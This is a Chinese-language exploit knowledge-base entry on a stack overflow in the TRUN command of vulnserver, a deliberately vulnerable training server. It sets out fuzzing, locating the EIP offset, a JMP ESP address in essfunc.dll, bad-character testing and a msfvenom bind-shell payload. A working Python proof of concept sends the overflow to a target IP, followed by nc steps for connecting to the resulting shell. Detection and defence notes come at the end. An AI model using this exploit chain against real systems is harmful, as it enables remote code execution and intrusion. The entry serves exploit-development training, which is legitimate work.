---
id: binary-pwn-stack-vulnserver-trun-eip-jmp-esp-bind-shell
title: vulnserver TRUN 栈溢出：SPIKE fuzz 定位 2002 字节 EIP 偏移，essfunc.dll JMP ESP 0x625011AF + NOP sled + msfvenom bind shell
type: scenario
domain: binary
path: binary/pwn/stack
technique: vulnserver-trun-stack-overflow-eip-jmp-esp-bind-shell
aliases:
- vulnserver TRUN
- TRUN 栈溢出
- 625011AF
- essfunc.dll JMP ESP
- OSCE vulnserver
- CTP vulnserver
- mona pc 2002
- windows/shell_bind_tcp
tags:
- pwn
- stack
- windows
- x86
- eip-overwrite
- jmp-esp
- shellcode
- bind-shell
- vulnserver
- oscp
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V751
  verified_at: '2026-11-14T12:15:27+08:00'
  notes: 已对照原文与 14 图核对：HELP 命令表、generic_send_tcp 模糊（Variablesize 5004/5005）、崩溃 EAX=TRUN /.:/+A 串与 EIP/ESP 覆盖、Wireshark TRUN /.:/ 与 5060 字节会话、5000 A 复现、EIP 6F43376F、!mona findmsp EIP offset 2002（ESP offset 2006）、A*2002+BBBB 验证 EIP=42424242 且 C 紧随其后、mona bytearray 仅 \x00 坏字符、!mona jmp -r esp -m essfunc.dll 首个 0x625011AF（ASLR/Rebase/SafeSEH False）、msfvenom windows/shell_bind_tcp EXITFUNC=thread -b \x00 355 字节、netstat 0.0.0.0:4444 LISTENING、nc 得到 Windows XP 5.1.2600 cmd 均一致。原文未给 vulnserver 版本/受影响版本，未设 affected_versions。未在当前环境复现。
---

## 一句话结论

vulnserver 的 `TRUN` 命令把参数原样拷入栈缓冲区且无长度校验：SPIKE 发送约 5000 字节即可覆盖 EIP，`mona pc 5000` 定位偏移为 2002；用 `essfunc.dll` 中无 ASLR/SafeSEH 的 `JMP ESP`（`0x625011AF`）作为跳板，EIP 之后放 16 字节 NOP sled + msfvenom 生成的 `windows/shell_bind_tcp` shellcode（355 字节，仅 `\x00` 为坏字符），即可让目标在 4444/tcp 打开 bind shell 并取得交互式 cmd。

## 原理

- **漏洞形态**：vulnserver 是 Windows 线程 TCP 服务（默认 9999），`TRUN` 命令把 `TRUN /.:/ ` 后的参数读入固定栈缓冲区，长度不受限，超长输入顺序覆盖 saved EBP 与返回地址（EIP）。
- **偏移定位**：`!mona pc 5000` 生成 5000 字节 cyclic pattern，崩溃时 EIP 为 `6F43376F`，`!mona findmsp` 指出 EIP 位于 pattern 偏移 2002；用 `"A"*2002 + "BBBB" + "C"*(5000-2004-...)` 验证 EIP=`0x42424242`，且 ESP 指向 B 之后、正好是可控缓冲区。
- **跳板选择**：`!mona jmp -r esp -m "essfunc.dll"` 在 essfunc.dll 找到 `0x625011AF`（`jmp esp`，PAGE_EXECUTE_READ，ASLR/SafeSEH 均为 False）。选择应用自带的 DLL 地址可兼容不同安装机器。
- **坏字符**：`!mona bytearray` 生成 `\x01-\xFF` 全字符测试，内存 dump 完整保留，说明唯一坏字符是 `\x00`；msfvenom 用 `-b "\x00"` 编码。
- **执行**：覆盖的返回地址指向 `jmp esp`，CPU 跳到 EIP 之后的 NOP sled，滑入 shellcode；`windows/shell_bind_tcp EXITFUNC=thread` 在目标 4444 端口监听，攻击者 nc 连接即得 cmd。
- **前提**：目标进程/模块未启用 ASLR（essfunc.dll 固定基址）、栈可执行（DEP 关闭或模块可执行）；现代系统开启 DEP/ASLR 时需换 ROP/绕过。

## 触发条件

- 目标运行 vulnserver.exe（Windows x86），9999/tcp 可达，`essfunc.dll` 已加载且基址固定。
- 目标未启用 DEP/ASLR/SafeSEH 等让该跳板失效的缓解（经典 OSCE/CTP 实验环境）。
- 仅用于授权测试与自有实验环境。

## 利用步骤

1. 侦察：`nc <target> 9999`，`HELP` 列出可用命令，确认 `TRUN [trun_value]`。
2. 模糊测试：SPIKE 模板 `s_readline(); s_string("TRUN "); s_string_variable("FUZZ");`，`generic_send_tcp <target> 9999 trun.spk 0 0`，观察 Vulnserver 崩溃。
3. 调试器确认 EAX 含 `TRUN /.:/` + A 串，EIP/ESP 被覆盖；Wireshark 跟随 TCP 流确认发送约 5000 字节。
4. 偏移：`!mona pc 5000` 生成 pattern，替换缓冲区后崩溃，`!mona findmsp` 得 EIP 偏移 2002。
5. 坏字符：`!mona bytearray` 去掉 `\x00` 后放入 `A*2002 + BBBB + badchars`，内存 dump 无缺失，确认唯一坏字符 `\x00`。
6. 找跳板：`!mona jmp -r esp -m "essfunc.dll"` 取 `0x625011AF`。
7. 生成 shellcode：`msfvenom -p windows/shell_bind_tcp EXITFUNC=thread -b "\x00" -f c`（355 字节）。
8. 组装并发送：`A*2002 + p32(0x625011AF) + b"\x90"*16 + shellcode + "C"*(5000-len(buffer))`。
9. 验证：目标 `netstat -an` 出现 `0.0.0.0:4444 LISTENING`，`nc <target> 4444` 得到 Windows cmd（文中 Windows XP 5.1.2600）。

## PoC

```python
#!/usr/bin/env python
import socket, struct
host, port = "192.168.1.129", 9999

# msfvenom -p windows/shell_bind_tcp EXITFUNC=thread -b "\x00" -f c（355 字节）
shellcode = ("\xdb\xcd\xd9\x74\x24\xf4\x5a\x33\xc9\xb1\x53\xbb\x44\xdc\x09"
             "\x7b\x31\x5a\x17\x83\xc2\x04\x03\x1e\xcf\xeb\x8e\x62\x07\x69"
             # ...省略中间字节...
             "\xc9\x17\x4a\x9a\x42\xf2\x6c\x09\x62\xd7")

buffer = b"A" * 2002
buffer += struct.pack("<I", 0x625011AF)   # essfunc.dll: jmp esp
buffer += b"\x90" * 16                    # nopsled
buffer += shellcode
buffer += b"C" * (5000 - len(buffer))

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((host, port))
s.recv(1024)
s.send(b"TRUN /.:/ " + buffer)
s.close()
```

```text
# 目标侧验证
netstat -an | findstr 4444
# TCP  0.0.0.0:4444  0.0.0.0:0  LISTENING

# 攻击侧
nc -v <target> 4444
Microsoft Windows XP [Version 5.1.2600]
C:\Documents and Settings\Administrator\Desktop\vulnserver> whoami
```

## 变体与关联

- 变体：DEP 开启时改用 ROP（VirtualProtect/ret2libc）或 `jmp esp` 之外的 gadget；ASLR 开启时先泄露模块基址。
- 变体：shellcode 可换 `windows/shell_reverse_tcp`，或空间不足时用 egghunter/短跳；ASCII 受限场景见 [[binary-pwn-stack-win32-ascii-charset-jmp-esp-alpha-mixed]]。
- 关联：[[binary-pwn-stack-win32-aslr-partial-overwrite-jmp-eax]]（Win32 ASLR 部分覆盖）、[[binary-pwn-stack-win32-seh-shortjump-egghunter-gmon]]（SEH + egghunter）、[[binary-pwn-stack-win32-short-buffer-egghunter-second-stage-other-commands]]（短缓冲区 egghunter）。

## 检测与防御

- 检测：9999 端口收到超长 `TRUN /.:/` 参数、进程崩溃（访问违例 EIP 为可控 pattern）；目标出现异常 4444 监听或 `jmp esp` 地址执行；EDR 对栈上 shellcode 执行与 bind shell 监听告警。
- 防御：对所有命令参数做长度/边界校验（`strncpy`/安全字符串函数）；启用 ASLR/DEP/SafeSEH/CFG，提高跳板与栈执行门槛；使用栈 canary 与编译期安全选项；监控服务崩溃与异常端口。
- 说明：原文为 OSCE/CTP 练习，在 Windows XP 上的 vulnserver 实测完成从 fuzz 到 bind shell 的完整利用；severity high（远程代码执行），confidence high（环境特定：无 DEP/ASLR）。
